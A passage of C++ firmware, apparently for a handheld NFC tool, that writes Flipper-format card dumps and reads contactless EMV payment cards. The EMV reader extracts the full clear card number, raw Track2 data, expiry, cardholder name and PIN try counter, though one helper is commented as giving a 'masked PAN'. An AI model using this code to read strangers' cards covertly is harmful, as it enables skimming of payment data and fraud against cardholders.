  while (pos % 4 != 0) out[pos++] = 0x00; return pos;
}

// Flipper .nfc serialiser (format per src/nfc_flipper_fmt.h).
inline String flipperNfc(const CardInfo& c, bool isClassic, const uint8_t* data,
                         int rows, int rowBytes, const char* subtype) {
  String s = "Filetype: Flipper NFC device\nVersion: 2\n";
  s += "Device type: ";
  s += isClassic ? "Mifare Classic\n" : "NTAG/Ultralight\n";
  s += "UID:";
  for (int i = 0; i < c.uid_len; i++) { char b[4]; snprintf(b, 4, " %02X", c.uid[i]); s += b; }
  char l[40];
  snprintf(l, sizeof l, "\nATQA: %02X %02X\nSAK: %02X\n", (c.atqa >> 8) & 0xFF, c.atqa & 0xFF, c.sak);
  s += l;
  if (isClassic) { snprintf(l, sizeof l, "Mifare Classic type: %s\n", subtype); s += l; }
  else           { snprintf(l, sizeof l, "NTAG/Ultralight type: %s\nPages total: %d\nPages read: %d\n", subtype, rows, rows); s += l; }
  for (int r = 0; r < rows; r++) {
    snprintf(l, sizeof l, isClassic ? "Block %d:" : "Page %d:", r); s += l;
    for (int b = 0; b < rowBytes; b++) { char h[4]; snprintf(h, 4, " %02X", data[r * rowBytes + b]); s += h; }
    s += "\n";
  }
  return s;
}

// Flipper Zero .nfc serializer for FeliCa (Version 4 unified header).
// Lite/Lite-S uses Data format version 1 (28 slots, 18 bytes each: SF1 SF2 + 16 data bytes)
// so it loads on all Flipper firmware versions (1.0, release, and dev).
inline String flipperFelicaNfc(const uint8_t idm[8], const uint8_t pmm[8], uint16_t sc,
                               const FelicaBlock* blocks, int nblocks) {
  int validRead = 0;
  if (blocks && nblocks > 0) {
    for (int i = 0; i < FELICA_FLIPPER_BLOCKS; i++) {
      uint8_t addr = FELICA_FLIPPER_ADDRS[i];
      for (int k = 0; k < nblocks; k++) {
        if (blocks[k].valid && blocks[k].addr == addr) { validRead++; break; }
      }
    }
  }
  bool isLite = (pmm[1] == 0xF0 || pmm[1] == 0xF1 || pmm[1] == 0xF2 || validRead > 0);

  String s;
  s.reserve(2400);
  s += "Filetype: Flipper NFC device\n";
  s += "Version: 4\n";
  s += "Device type: FeliCa\n";
  char line[80];
  snprintf(line, sizeof(line), "UID: %02X %02X %02X %02X %02X %02X %02X %02X\n",
           idm[0], idm[1], idm[2], idm[3], idm[4], idm[5], idm[6], idm[7]);
  s += line;
  s += "# FeliCa specific data\n";
  snprintf(line, sizeof(line), "Data format version: %d\n", isLite ? 1 : 2);
  s += line;
  snprintf(line, sizeof(line), "Manufacture id: %02X %02X %02X %02X %02X %02X %02X %02X\n",
           idm[0], idm[1], idm[2], idm[3], idm[4], idm[5], idm[6], idm[7]);
  s += line;
  snprintf(line, sizeof(line), "Manufacture parameter: %02X %02X %02X %02X %02X %02X %02X %02X\n",
           pmm[0], pmm[1], pmm[2], pmm[3], pmm[4], pmm[5], pmm[6], pmm[7]);
  s += line;
  s += "IC Type: ";
  s += felicaIcTypeName(pmm);
  s += "\n\n";

  if (isLite) {
    s += "# Felica Lite specific data\n";
    snprintf(line, sizeof(line), "Blocks total: %d\nBlocks read: %d\n", FELICA_FLIPPER_BLOCKS, validRead);
    s += line;
    for (int i = 0; i < FELICA_FLIPPER_BLOCKS; i++) {
      uint8_t addr = FELICA_FLIPPER_ADDRS[i];
      const FelicaBlock* found = nullptr;
      if (blocks && nblocks > 0) {
        for (int k = 0; k < nblocks; k++) {
          if (blocks[k].valid && blocks[k].addr == addr) { found = &blocks[k]; break; }
        }
      }
      if (found) {
        char bl[80];
        int p = snprintf(bl, sizeof(bl), "Block %d: 00 00", i);
        for (int j = 0; j < 16; j++) p += snprintf(bl + p, sizeof(bl) - p, " %02X", found->data[j]);
        s += bl;
        s += "\n";
      } else {
        // Mark unread or write-only blocks (such as CK 0x87 and dynamic MAC blocks) with SF1=01 SF2=A8.
        snprintf(line, sizeof(line), "Block %d: 01 A8 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00\n", i);
        s += line;
      }
    }
  } else {
    s += "# Felica Standard specific data\n";
    snprintf(line, sizeof(line), "System found: %d\n", sc ? 1 : 0);
    s += line;
    if (sc) {
      snprintf(line, sizeof(line), "\nSystem 00: %04X\nArea found: 0\nService found: 0\nPublic blocks read: 0\n", sc);
      s += line;
    }
  }
  return s;
}

// ---- ISO-DEP (ISO14443-4 APDU) + EMV reader (ported from V1) ----
static uint8_t nfc_i_block_num = 0;
uint8_t* apdu_xcv(const uint8_t* apdu, int apdu_len, int* rx_len, int timeout_ms) {
    static uint8_t tx_buf[270];   // BUG4 fix: was 80
    static uint8_t result_buf[1024];
    *rx_len = 0;
    if (apdu_len + 1 > (int)sizeof(tx_buf)) return NULL;

    int real_to = abs(timeout_ms);

    // Wrap APDU in I-block: PCB + APDU
    tx_buf[0] = 0x02 | (nfc_i_block_num & 1);
    memcpy(tx_buf + 1, apdu, apdu_len);

    int resp_len;
    uint8_t* resp = transceive(tx_buf, apdu_len + 1, &resp_len, timeout_ms);
    if (!resp || resp_len < 1) return NULL;

    // Reassemblage reponse : chainage PICC (I-block M=1 -> R(ACK) -> bloc suivant) + WTX.
    // ISO14443-4 block-number rule aligned with Proxmark iso14_apdu: at EACH I-block (or
    // R(ACK)) received whose number == ours, we toggle ours; the R(ACK) we send back carries
    // OUR number (toggled), NOT the card's. (The old code sent back the card's number -> the
    // card re-sent the same block in a loop -> large records >256B broken.)
    int result_len = 0;
    for (int retries = 0; retries < 40 && resp && resp_len >= 1; retries++) {
        uint8_t pcb = resp[0];
        bool is_iblock = (pcb & 0xC0) == 0x00;         // I-block : b8b7 = 00
        bool is_rack   = (pcb & 0xD0) == 0x80;         // R-block ACK (bit ACK=0)
        int  doff      = 1 + ((pcb & 0x08) ? 1 : 0) + ((pcb & 0x04) ? 1 : 0);  // PCB [+CID] [+NAD]

        // toggle du block-number a la reception (cf Proxmark l.3538-3544)
        if ((is_iblock || is_rack) && ((pcb & 0x01) == (nfc_i_block_num & 1)))
            nfc_i_block_num ^= 1;

        // I-block avec chainage (M=1) : accumule puis R(ACK) pour reclamer la suite
        if (is_iblock && (pcb & 0x10)) {
            int plen = resp_len - doff - 2;            // strip PCB(+CID/NAD) + CRC (le FIFO garde le CRC)
            if (plen < 0) plen = 0;
            if (result_len + plen <= (int)sizeof(result_buf)) {
                memcpy(result_buf + result_len, resp + doff, plen); result_len += plen; }
            uint8_t rack = 0xA2 | (nfc_i_block_num & 1);   // R(ACK) with OUR block-number toggled
            if (0) Serial.printf("[ISO] CHAIN +%d (total=%d) R(ACK)=%02X\n", plen, result_len, rack);
            resp = transceive(&rack, 1, &resp_len, -real_to);  // negative = no STOP_ALL
            continue;
        }

        // I-block final (M=0) : dernier ou unique fragment
        if (is_iblock && !(pcb & 0x10)) {
            int plen = resp_len - doff - 2;            // strip PCB(+CID/NAD) + CRC
            if (plen < 0) plen = 0;
            if (result_len + plen <= (int)sizeof(result_buf)) {
                memcpy(result_buf + result_len, resp + doff, plen); result_len += plen; }
            break;
        }

        // S-WTX : la carte demande du temps
        if ((pcb & 0xC0) == 0xC0 && (pcb & 0x30) == 0x30) {
            uint8_t wtxm = (resp_len > 1) ? (resp[1] & 0x3F) : 1;
            if (0) Serial.printf("[ISO] S-WTX (%d)\n", wtxm);
            uint8_t wtx_resp[2] = {0xF2, wtxm};
            resp = transceive(wtx_resp, 2, &resp_len, -2000);
            continue;
        }

        if (0) Serial.printf("[ISO] PCB:%02X\n", pcb);
        break;
    }

    if (result_len == 0) return NULL;
    *rx_len = result_len;
    return result_buf;
}
struct EmvCard {
    char card_type[16];
    char pan[24];
    char expiry[10];
    char effective[10];
    char holder[27];
    char app_label[20];
    char aid_hex[34];
    uint16_t country_code;
    uint16_t currency_code;
    char language[6];
    char track2[42];
    char auth_method[48];
    char usage[48];
    char service_code[8];
    uint16_t atc;
    uint8_t pin_tries;
    uint8_t pan_seq;
    bool valid;
};

const char* emv_country_name(uint16_t c) {
    switch(c) {
        case 0x0036: return "Australia"; case 0x0056: return "Belgium";
        case 0x0076: return "Brazil"; case 0x0124: return "Canada";
        case 0x0156: return "China"; case 0x0203: return "Czech Rep.";
        case 0x0208: return "Denmark"; case 0x0246: return "Finland";
        case 0x0250: return "France"; case 0x0276: return "Germany";
        case 0x0300: return "Greece"; case 0x0344: return "Hong Kong";
        case 0x0348: return "Hungary"; case 0x0356: return "India";
        case 0x0372: return "Ireland"; case 0x0376: return "Israel";
        case 0x0380: return "Italy"; case 0x0392: return "Japan";
        case 0x0410: return "S. Korea"; case 0x0442: return "Luxembourg";
        case 0x0458: return "Malaysia"; case 0x0484: return "Mexico";
        case 0x0528: return "Netherlands"; case 0x0554: return "New Zealand";
        case 0x0578: return "Norway"; case 0x0616: return "Poland";
        case 0x0620: return "Portugal"; case 0x0642: return "Romania";
        case 0x0643: return "Russia"; case 0x0702: return "Singapore";
        case 0x0710: return "S. Africa"; case 0x0724: return "Spain";
        case 0x0752: return "Sweden"; case 0x0756: return "Switzerland";
        case 0x0764: return "Thailand"; case 0x0792: return "Turkey";
        case 0x0804: return "Ukraine"; case 0x0826: return "UK";
        case 0x0840: return "USA"; case 0x0978: return "EU";
        default: { static char b[6]; snprintf(b,6,"%04X",c); return b; }
    }
}

const char* emv_currency_name(uint16_t c) {
    switch(c) {
        case 0x0036: return "AUD"; case 0x0124: return "CAD";
        case 0x0156: return "CNY"; case 0x0203: return "CZK";
        case 0x0208: return "DKK"; case 0x0348: return "HUF";
        case 0x0356: return "INR"; case 0x0376: return "ILS";
        case 0x0392: return "JPY"; case 0x0410: return "KRW";
        case 0x0458: return "MYR"; case 0x0484: return "MXN";
        case 0x0554: return "NZD"; case 0x0578: return "NOK";
        case 0x0616: return "PLN"; case 0x0643: return "RUB";
        case 0x0702: return "SGD"; case 0x0710: return "ZAR";
        case 0x0752: return "SEK"; case 0x0756: return "CHF";
        case 0x0764: return "THB"; case 0x0792: return "TRY";
        case 0x0826: return "GBP"; case 0x0840: return "USD";
        case 0x0978: return "EUR"; case 0x0986: return "BRL";
        default: { static char b[6]; snprintf(b,6,"%04X",c); return b; }
    }
}

// Helper: scan response for a 1-byte TLV tag, return pointer to value and set *out_len
uint8_t* emv_find_tag1(uint8_t* buf, int buf_len, uint8_t tag, int* out_len) {
    for (int i = 0; i < buf_len - 2; i++) {
        if (buf[i] == tag) {
            int tl = buf[i+1];
            if (tl > 0 && i+2+tl <= buf_len) { *out_len = tl; return buf+i+2; }
        }
    }
    *out_len = 0; return nullptr;
}
// Helper: scan for 2-byte TLV tag (e.g. 5F24, 9F12)
uint8_t* emv_find_tag2(uint8_t* buf, int buf_len, uint8_t t1, uint8_t t2, int* out_len) {
    for (int i = 0; i < buf_len - 3; i++) {
        if (buf[i] == t1 && buf[i+1] == t2) {
            int tl = buf[i+2];
            if (tl > 0 && i+3+tl <= buf_len) { *out_len = tl; return buf+i+3; }
        }
    }
    *out_len = 0; return nullptr;
}

// Extract masked PAN from BCD bytes (tag 5A or Track2 before 'D')
void emv_extract_pan(EmvCard& emv, uint8_t* bcd, int bcd_len, bool is_track2) {
    if (emv.pan[0] != 0) return;
    char full[24] = {};
    for (int j = 0; j < bcd_len && j < 11; j++)
        snprintf(full + j*2, 3, "%02X", bcd[j]);
    if (is_track2) {
        char* sep = strchr(full, 'D');
        if (sep) *sep = 0;
    }
    int pl = strlen(full);
    while (pl > 0 && (full[pl-1] == 'F' || full[pl-1] == 'f')) full[--pl] = 0;
    if (pl >= 8) {
        // PAN en clair complet (avec espaces tous les 4 chiffres)
        char tmp[24] = {};
        int t = 0;
        for (int i = 0; i < pl && t < 22; i++) {
            if (i > 0 && i % 4 == 0) tmp[t++] = ' ';
            tmp[t++] = full[i];
        }
        strncpy(emv.pan, tmp, sizeof(emv.pan) - 1);
    }
}

EmvCard nfc_read_emv() {
    EmvCard emv = {};
    nfc_i_block_num = 0;

    // Step 1: SELECT PPSE
    uint8_t ppse[] = {0x00, 0xA4, 0x04, 0x00, 0x0E,
        0x32, 0x50, 0x41, 0x59, 0x2E, 0x53, 0x59, 0x53, 0x2E,
        0x44, 0x44, 0x46, 0x30, 0x31, 0x00};
    int rx_len;
    uint8_t* resp = apdu_xcv(ppse, sizeof(ppse), &rx_len, 500);
    Serial.printf("[EMV] PPSE resp: %d bytes\n", rx_len);
    int aid_len = 0;
    uint8_t aid[16];

    // Collect ALL AIDs from PPSE (multi-AID scan like Raspyjack)
    uint8_t all_aids[8][16];
    int all_aid_lens[8];
    int num_aids = 0;
    if (resp && rx_len >= 4) {
        Serial.printf("[EMV] PPSE OK: %d bytes\n", rx_len);
        // Scan for all 0x4F tags
        for (int pos = 0; pos < rx_len - 2 && num_aids < 8; pos++) {
            if (resp[pos] == 0x4F && pos+1 < rx_len) {
                int al = resp[pos+1];
                if (al > 0 && al <= 16 && pos+2+al <= rx_len) {
                    memcpy(all_aids[num_aids], resp+pos+2, al);
                    all_aid_lens[num_aids] = al;
                    num_aids++;
                    pos += 1 + al;
                }
            }
        }
        Serial.printf("[EMV] Found %d AIDs in PPSE\n", num_aids);
        if (num_aids > 0) { aid_len = all_aid_lens[0]; memcpy(aid, all_aids[0], aid_len); }
    }

    // If PPSE failed (6A83 = file not found), try known AIDs directly
    if (aid_len == 0) {
        Serial.println("[EMV] PPSE failed, trying known AIDs...");
        // Fallback AIDs from Raspyjack _FALLBACK_AIDS
        static const uint8_t KNOWN_AIDS[][7] = {
            {0xA0,0x00,0x00,0x00,0x03,0x10,0x10}, // Visa
            {0xA0,0x00,0x00,0x00,0x04,0x10,0x10}, // Mastercard
            {0xA0,0x00,0x00,0x00,0x42,0x10,0x10}, // CB
            {0xA0,0x00,0x00,0x00,0x42,0x20,0x10}, // CB Debit
            {0xA0,0x00,0x00,0x00,0x42,0x30,0x10}, // CB3
            {0xA0,0x00,0x00,0x00,0x42,0x40,0x10}, // CB4
            {0xA0,0x00,0x00,0x00,0x03,0x20,0x10}, // Visa Electron
            {0xA0,0x00,0x00,0x00,0x04,0x20,0x10}, // MC Debit
            {0xA0,0x00,0x00,0x00,0x04,0x30,0x60}, // Maestro
        };
        static const int NUM_AIDS = sizeof(KNOWN_AIDS)/sizeof(KNOWN_AIDS[0]);
        for (int a = 0; a < NUM_AIDS && aid_len == 0; a++) {
            uint8_t sel[14] = {0x00, 0xA4, 0x04, 0x00, 0x07};
            memcpy(sel + 5, KNOWN_AIDS[a], 7);
            sel[12] = 0x00;
            resp = apdu_xcv(sel, 13, &rx_len, 500);
            if (resp && rx_len >= 4 && resp[rx_len-2] == 0x90 && resp[rx_len-1] == 0x00) {
                aid_len = 7;
                memcpy(aid, KNOWN_AIDS[a], 7);
                Serial.printf("[EMV] Direct AID: ");
                for (int i = 0; i < 7; i++) Serial.printf("%02X", aid[i]);
                Serial.println();
            }
        }
    }

    // Build final AID list: PPSE AIDs + fallback
    if (aid_len == 0 && num_aids == 0) { Serial.println("[EMV] No AID found"); return emv; }
    // If we only have 1 AID (from fallback or single PPSE), try it
    // If multi PPSE, loop below tries each
    if (num_aids == 0 && aid_len > 0) { num_aids = 1; memcpy(all_aids[0], aid, aid_len); all_aid_lens[0] = aid_len; }

    // Try each AID until one produces PAN
    for (int aid_idx = 0; aid_idx < num_aids; aid_idx++) {
    aid_len = all_aid_lens[aid_idx];
    memcpy(aid, all_aids[aid_idx], aid_len);
    emv = {}; // reset for each attempt

    // Store AID hex
    for (int i = 0; i < aid_len && i < 16; i++)
        snprintf(emv.aid_hex + i*2, 3, "%02X", aid[i]);
    Serial.printf("[EMV] Trying AID #%d: %s\n", aid_idx, emv.aid_hex);

    // Step 2: SELECT AID
    uint8_t sel_aid[22] = {0x00, 0xA4, 0x04, 0x00, (uint8_t)aid_len};
    memcpy(sel_aid + 5, aid, aid_len);
    sel_aid[5 + aid_len] = 0x00;
    resp = apdu_xcv(sel_aid, 6 + aid_len, &rx_len, 500);
    Serial.printf("[EMV] SELECT AID resp: %d bytes\n", rx_len);
    if (!resp || rx_len < 4) { Serial.println("[EMV] SELECT AID failed"); return emv; }

    // Card type from AID
    if (aid_len >= 5 && aid[0]==0xA0 && aid[1]==0x00 && aid[2]==0x00 && aid[3]==0x00) {
        if (aid[4]==0x04) strcpy(emv.card_type, "Mastercard");
        else if (aid[4]==0x03) strcpy(emv.card_type, "Visa");
        else if (aid[4]==0x42) strcpy(emv.card_type, "CB");
        else if (aid[4]==0x25) strcpy(emv.card_type, "Amex");
        else if (aid[4]==0x65) strcpy(emv.card_type, "JCB");
        else strcpy(emv.card_type, "Unknown");
    } else strcpy(emv.card_type, "Unknown");

    // Extract app label (tag 50) from SELECT AID response
    int tl = 0;
    uint8_t* tv = emv_find_tag1(resp, rx_len, 0x50, &tl);
    if (tv && tl > 0 && tl < 20) { memcpy(emv.app_label, tv, tl); emv.app_label[tl] = 0; }
    // Fallback: Application Preferred Name (tag 9F12)
    if (emv.app_label[0] == 0) {
        tv = emv_find_tag2(resp, rx_len, 0x9F, 0x12, &tl);
        if (tv && tl > 0 && tl < 20) { memcpy(emv.app_label, tv, tl); emv.app_label[tl] = 0; }
    }
    // Language (tag 5F2D) from SELECT AID
    tv = emv_find_tag2(resp, rx_len, 0x5F, 0x2D, &tl);
    if (tv && tl >= 2) { emv.language[0]=tv[0]; emv.language[1]=tv[1]; emv.language[2]=0; }

    // Step 3: GPO with dynamic PDOL (from Raspyjack _emv_reader.py)
    // Find PDOL (tag 9F38) in SELECT AID response
    int pdol_len = 0;
    uint8_t* pdol_raw = emv_find_tag2(resp, rx_len, 0x9F, 0x38, &pdol_len);

    // Build PDOL data from card's requested tags
    uint8_t pdol_data[64];
    int pdol_data_len = 0;
    if (pdol_raw && pdol_len > 0) {
        int pi = 0;
        while (pi < pdol_len && pdol_data_len < 60) {
            uint16_t ptag = pdol_raw[pi++];
            if ((ptag & 0x1F) == 0x1F && pi < pdol_len)
                ptag = (ptag << 8) | pdol_raw[pi++];
            if (pi >= pdol_len) break;
            uint8_t plen = pdol_raw[pi++];
            // Provide known terminal values (matching Raspyjack PDOL_VALUES)
            const uint8_t* val = nullptr; int vlen = 0;
            // PDOL terminal values — matched to Raspyjack PDOL_VALUES
            static const uint8_t V_TTQ[]  = {0xA6, 0x00, 0x00, 0x00}; // contactless MSD+qVSDC
            static const uint8_t V_TC[]   = {0xF0, 0x00, 0xF0, 0xA0, 0x01}; // terminal cap (9F40)
            static const uint8_t V_AMT[]  = {0x00, 0x00, 0x00, 0x00, 0x01, 0x00};
            static const uint8_t V_AMTO[] = {0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
            static const uint8_t V_CTRY[] = {0x02, 0x50}; // France
            static const uint8_t V_CURR[] = {0x09, 0x78}; // EUR
            static const uint8_t V_DATE[] = {0x26, 0x08, 0x31};
            static const uint8_t V_TYPE[] = {0x00};
            static const uint8_t V_UNPR[] = {0x82, 0x3D, 0xDE, 0x7A};
            static const uint8_t V_TVR[]  = {0x00, 0x00, 0x00, 0x00, 0x00};
            static const uint8_t V_59[]   = {0xC8, 0x80, 0x00};
            static const uint8_t V_5A[]   = {0x00};
            static const uint8_t V_58[]   = {0x01};
            static const uint8_t V_6C[]   = {0x00, 0x01}; // mag stripe app ver
            static const uint8_t V_33[]   = {0xE0, 0xF0, 0xC8}; // terminal capabilities
            static const uint8_t V_35[]   = {0x22}; // terminal type (contactless)
            static const uint8_t V_34[]   = {0x00, 0x00, 0x00}; // CVM results
            static const uint8_t V_09[]   = {0x00, 0x02}; // app version
            static const uint8_t V_41[]   = {0x00, 0x00, 0x00, 0x01}; // tx seq counter
            switch (ptag) {
                case 0x9F66: val = V_TTQ;  vlen = 4; break;
                case 0x9F40: val = V_TC;   vlen = 5; break;
                case 0x9F02: val = V_AMT;  vlen = 6; break;
                case 0x9F03: val = V_AMTO; vlen = 6; break;
                case 0x9F1A: val = V_CTRY; vlen = 2; break;
                case 0x5F2A: val = V_CURR; vlen = 2; break;
                case 0x9A:   val = V_DATE; vlen = 3; break;
                case 0x9C:   val = V_TYPE; vlen = 1; break;
                case 0x9F37: val = V_UNPR; vlen = 4; break;
                case 0x95:   val = V_TVR;  vlen = 5; break;
                case 0x9F59: val = V_59;   vlen = 3; break;
                case 0x9F5A: val = V_5A;   vlen = 1; break;
                case 0x9F58: val = V_58;   vlen = 1; break;
                case 0x9F6C: val = V_6C;   vlen = 2; break;
                case 0x9F33: val = V_33;   vlen = 3; break;
                case 0x9F35: val = V_35;   vlen = 1; break;
                case 0x9F34: val = V_34;   vlen = 3; break;
                case 0x9F09: val = V_09;   vlen = 2; break;
                case 0x9F41: val = V_41;   vlen = 4; break;
                default:     val = nullptr; vlen = 0; break;
            }
            for (int k = 0; k < plen && pdol_data_len < 60; k++) {
                pdol_data[pdol_data_len++] = (val && k < vlen) ? val[k] : 0x00;
            }
        }
        Serial.printf("[EMV] PDOL: %d tags → %d bytes data\n", pdol_len, pdol_data_len);
    }

    // Build GPO APDU: 80 A8 00 00 [Lc] 83 [pdol_data_len] [pdol_data] 00
    uint8_t gpo[72] = {0x80, 0xA8, 0x00, 0x00};
    int gpo_len;
    if (pdol_data_len > 0) {
        gpo[4] = (uint8_t)(pdol_data_len + 2);
        gpo[5] = 0x83;
        gpo[6] = (uint8_t)pdol_data_len;
        memcpy(gpo + 7, pdol_data, pdol_data_len);
        gpo[7 + pdol_data_len] = 0x00;
        gpo_len = 8 + pdol_data_len;
    } else {
        gpo[4] = 0x02; gpo[5] = 0x83; gpo[6] = 0x00; gpo[7] = 0x00;
        gpo_len = 8;
    }
    resp = apdu_xcv(gpo, gpo_len, &rx_len, 1000);
    Serial.printf("[EMV] GPO resp: %d bytes\n", rx_len);

    // Step 4: READ RECORD — parse AFL (tag 0x94) from GPO response
    uint8_t afl[32]; int afl_len = 0;
    if (resp && rx_len > 4) {
        // Try tag 0x94
        tv = emv_find_tag1(resp, rx_len, 0x94, &tl);
        if (tv && tl >= 4 && tl <= 32) { memcpy(afl, tv, tl); afl_len = tl; }
        // Fallback: Format 1 (tag 0x80) — AFL starts at byte 2
        if (afl_len == 0) {
            tv = emv_find_tag1(resp, rx_len, 0x80, &tl);
            if (tv && tl > 2 && tl - 2 <= 32) { memcpy(afl, tv + 2, tl - 2); afl_len = tl - 2; }
        }
    }
    // Parse AFL entries (4 bytes each: SFI|rec_start|rec_end|offline)
    if (afl_len < 4) { afl[0]=0x08; afl[1]=1; afl[2]=4; afl[3]=0; afl_len=4; } // fallback SFI=1 rec 1-4
    Serial.printf("[EMV] AFL: %d bytes → ", afl_len);
    for (int i = 0; i < afl_len; i++) Serial.printf("%02X ", afl[i]);
    Serial.println();

    // BUG5 fix: Check for PAN/Track2 in GPO response (Visa qVSDC mode)
    if (emv.pan[0] == 0 && resp && rx_len > 4) {
        tv = emv_find_tag1(resp, rx_len, 0x5A, &tl);
        if (tv && tl >= 6) emv_extract_pan(emv, tv, tl, false);
        tv = emv_find_tag1(resp, rx_len, 0x57, &tl);
        if (tv && tl >= 8) emv_extract_pan(emv, tv, tl, true);
        tv = emv_find_tag2(resp, rx_len, 0x5F, 0x24, &tl);
        if (tv && tl >= 3 && emv.expiry[0] == 0)
            snprintf(emv.expiry, sizeof(emv.expiry), "%02X/%02X", tv[1], tv[0]);
    }

    // Breadth-first: read FIRST record of each SFI, then remaining records
    // This ensures we reach SFI=3 (PAN) before SFI=2 rec 4 kills the card
    int afl_entries = afl_len / 4;
    int total_fails = 0;
    int n_afl = afl_len / 4;
    uint8_t sfi_dead[8] = {};
    for (int depth = 0; depth < 10 && total_fails < 6; depth++) {
        bool reverse = (depth > 0 && emv.pan[0] != 0); // reverse order after PAN found
        for (int _idx = 0; _idx < n_afl && total_fails < 6; _idx++) {
            int aidx = reverse ? (n_afl - 1 - _idx) : _idx;
            if (sfi_dead[aidx]) continue;
            int ai = aidx * 4;
            int sfi = afl[ai] >> 3;
            int rec_start = afl[ai + 1];
            int rec_end = afl[ai + 2];
            if (sfi > 30 || rec_start > rec_end || rec_end > 20) continue;
            int rec = rec_start + depth;
            if (rec > rec_end) continue;
            uint8_t rr[] = {0x00, 0xB2, (uint8_t)rec, (uint8_t)((sfi << 3) | 0x04), 0x00};
            resp = apdu_xcv(rr, sizeof(rr), &rx_len, -500);
            if (!resp || rx_len < 4) { sfi_dead[aidx] = 1; total_fails++; continue; }
            total_fails = 0;
            if (rx_len >= 2 && resp[rx_len-2] == 0x6A) continue; // record not found → try next
            if (rx_len >= 2 && resp[rx_len-2] == 0x69) continue; // conditions not satisfied → try next

            // PAN (tag 5A)
            tv = emv_find_tag1(resp, rx_len, 0x5A, &tl);
            if (tv && tl >= 6) emv_extract_pan(emv, tv, tl, false);

            // Track2 (tag 57) — extract PAN + store raw hex
            tv = emv_find_tag1(resp, rx_len, 0x57, &tl);
            if (tv && tl >= 8) {
                emv_extract_pan(emv, tv, tl, true);
                if (emv.track2[0] == 0) {
                    for (int j = 0; j < tl && j < 20; j++)
                        snprintf(emv.track2 + j*2, 3, "%02X", tv[j]);
                }
            }

            // Expiry (tag 5F24) — format MM/20YY
            tv = emv_find_tag2(resp, rx_len, 0x5F, 0x24, &tl);
            if (tv && tl >= 3 && emv.expiry[0] == 0)
                snprintf(emv.expiry, sizeof(emv.expiry), "%02X/20%02X", tv[1], tv[0]);

            // Effective date (tag 5F25)
            tv = emv_find_tag2(resp, rx_len, 0x5F, 0x25, &tl);
            if (tv && tl >= 3 && emv.effective[0] == 0)
                snprintf(emv.effective, sizeof(emv.effective), "%02X/20%02X", tv[1], tv[0]);

            // Cardholder name (tag 5F20)
            tv = emv_find_tag2(resp, rx_len, 0x5F, 0x20, &tl);
            if (tv && tl > 0 && tl < 27 && emv.holder[0] == 0) {
                memcpy(emv.holder, tv, tl); emv.holder[tl] = 0;
            }

            // App label (tag 50 or 9F12 fallback)
            if (emv.app_label[0] == 0) {
                tv = emv_find_tag1(resp, rx_len, 0x50, &tl);
                if (tv && tl > 0 && tl < 20) { memcpy(emv.app_label, tv, tl); emv.app_label[tl] = 0; }
            }
            if (emv.app_label[0] == 0) {
                tv = emv_find_tag2(resp, rx_len, 0x9F, 0x12, &tl);
                if (tv && tl > 0 && tl < 20) { memcpy(emv.app_label, tv, tl); emv.app_label[tl] = 0; }
            }

            // Country (tag 5F28) — store as uint16_t BCD
            tv = emv_find_tag2(resp, rx_len, 0x5F, 0x28, &tl);
            if (tv && tl >= 2 && emv.country_code == 0)
                emv.country_code = (tv[0] << 8) | tv[1];

            // Currency (tag 9F42 or 5F2A)
            tv = emv_find_tag2(resp, rx_len, 0x9F, 0x42, &tl);
            if (tv && tl >= 2 && emv.currency_code == 0)
                emv.currency_code = (tv[0] << 8) | tv[1];
            if (emv.currency_code == 0) {
                tv = emv_find_tag2(resp, rx_len, 0x5F, 0x2A, &tl);
                if (tv && tl >= 2) emv.currency_code = (tv[0] << 8) | tv[1];
            }

            // Language (tag 5F2D)
            if (emv.language[0] == 0) {
                tv = emv_find_tag2(resp, rx_len, 0x5F, 0x2D, &tl);
                if (tv && tl >= 2) { emv.language[0]=tv[0]; emv.language[1]=tv[1]; emv.language[2]=0; }
            }

            // PAN sequence (tag 5F34)
            tv = emv_find_tag2(resp, rx_len, 0x5F, 0x34, &tl);
            if (tv && tl >= 1) emv.pan_seq = tv[0];

            // CVM List (tag 8E) — decode auth methods
            tv = emv_find_tag1(resp, rx_len, 0x8E, &tl);
            if (tv && tl >= 10 && emv.auth_method[0] == 0) {
                char* p = emv.auth_method;
                for (int k = 8; k + 1 < tl && p - emv.auth_method < 40; k += 2) {
                    uint8_t method = tv[k] & 0x3F;
                    const char* sep = (p > emv.auth_method) ? "+" : "";
                    int rem = (int)sizeof(emv.auth_method) - (int)(p - emv.auth_method); // clamp snprintf to remaining space
                    if (method == 0x01) p += snprintf(p, rem, "%sPIN", sep);
                    else if (method == 0x02) p += snprintf(p, rem, "%sOnlinePIN", sep);
                    else if (method == 0x04) p += snprintf(p, rem, "%sEncPIN", sep);
                    else if (method == 0x1E) p += snprintf(p, rem, "%sSig", sep);
                    else if (method == 0x1F) p += snprintf(p, rem, "%sNoCVM", sep);
                    else if (method == 0x20) p += snprintf(p, rem, "%sMobile", sep);
                }
            }

            // AUC (tag 9F07) — decode authorized usages
            tv = emv_find_tag2(resp, rx_len, 0x9F, 0x07, &tl);
            if (tv && tl >= 2 && emv.usage[0] == 0) {
                char* p = emv.usage;
                if (tv[0] & 0x80) p += snprintf(p, 8, "Cash");
                if (tv[0] & 0x20) p += snprintf(p, 10, "%sGoods", p > emv.usage ? "," : "");
                if (tv[0] & 0x08) p += snprintf(p, 12, "%sServices", p > emv.usage ? "," : "");
                if (tv[0] & 0x02) p += snprintf(p, 8, "%sATM", p > emv.usage ? "," : "");
            }
        } // for ai (each AFL entry)
    } // for depth (breadth-first)

    // Step 5: GET DATA — ATC (9F36)
    uint8_t get_atc[] = {0x80, 0xCA, 0x9F, 0x36, 0x00};
    resp = apdu_xcv(get_atc, sizeof(get_atc), &rx_len, 200);
    if (resp && rx_len >= 4) {
        tv = emv_find_tag2(resp, rx_len, 0x9F, 0x36, &tl);
        if (tv && tl >= 2) emv.atc = (tv[0] << 8) | tv[1];
    }

    // GET DATA — PIN try counter (9F17)
    uint8_t get_pin[] = {0x80, 0xCA, 0x9F, 0x17, 0x00};
    resp = apdu_xcv(get_pin, sizeof(get_pin), &rx_len, 200);
    if (resp && rx_len >= 3) {
        tv = emv_find_tag2(resp, rx_len, 0x9F, 0x17, &tl);
        if (tv && tl >= 1) emv.pin_tries = tv[0];
    }

    emv.valid = (emv.pan[0] != 0);
    if (emv.valid) {
        Serial.printf("[EMV] AID #%d OK: PAN=%s Type=%s App=%s ATC=%d\n",
            aid_idx, emv.pan, emv.card_type, emv.app_label, emv.atc);
        return emv; // found PAN, done
    }
